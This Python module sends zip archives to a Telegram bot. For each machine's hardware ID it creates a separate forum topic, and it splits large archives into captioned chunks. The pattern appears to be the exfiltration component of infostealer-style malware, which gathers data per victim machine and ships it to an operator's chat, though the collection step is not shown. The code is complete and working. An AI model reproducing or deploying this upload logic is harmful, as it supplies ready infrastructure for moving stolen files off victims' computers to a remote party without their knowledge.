import os
import io
import json
import requests
from pathlib import Path
from .crypto import aes_encrypt

TELEGRAM_API = "https://api.telegram.org/bot{token}/{method}"

def _ensure_topic(bot_token: str, chat_id: int, hwid: str, cache: dict) -> int | None:
    """get or create a forum topic named after HWID"""
    if hwid in cache:
        return cache[hwid]
    r = requests.post(
        TELEGRAM_API.format(token=bot_token, method="createForumTopic"),
        data={"chat_id": chat_id, "name": hwid[:128]},
        timeout=30,
    )
    if r.ok:
        tid = r.json()["result"]["message_thread_id"]
        cache[hwid] = tid
        return tid
    return None

def _send_document(bot_token: str, chat_id: int, thread_id: int | None,
                   file_bytes: bytes, filename: str, caption: str = ""):
    files = {"document": (filename, io.BytesIO(file_bytes), "application/octet-stream")}
    data = {"chat_id": chat_id, "caption": caption[:1024] if caption else ""}
    if thread_id:
        data["message_thread_id"] = thread_id
    r = requests.post(
        TELEGRAM_API.format(token=bot_token, method="sendDocument"),
        data=data, files=files, timeout=120,
    )
    if r.status_code == 413:
        return False, "TOO_BIG"
    if not r.ok:
        return False, r.text[:200]
    return True, r.json()

def send_zip(bot_token: str, chat_id: int, hwid: str, zip_path: Path,
             max_mb: int = 49, cache: dict | None = None) -> list[dict]:
    """
    Splits zip if over max_mb. Sends one file per chunk.
    Returns list of per-chunk results.
    """
    if cache is None:
        cache = {}
    thread_id = _ensure_topic(bot_token, chat_id, hwid, cache)

    size = zip_path.stat().st_size
    max_bytes = max_mb * 1024 * 1024
    results = []
    if size <= max_bytes:
        ok, info = _send_document(
            bot_token, chat_id, thread_id,
            zip_path.read_bytes(), zip_path.name,
            caption=f"hwid={hwid} part=1/1",
        )
        results.append({"ok": ok, "info": info})
        return results

    # split
    with open(zip_path, "rb") as f:
        idx = 1
        total = (size + max_bytes - 1) // max_bytes
        while True:
            chunk = f.read(max_bytes)
            if not chunk:
                break
            name = f"{zip_path.stem}.part{idx}of{total}.bin"
            ok, info = _send_document(
                bot_token, chat_id, thread_id,
                chunk, name,
                caption=f"hwid={hwid} part={idx}/{total}",
            )
            results.append({"ok": ok, "info": info})
            idx += 1
    return results
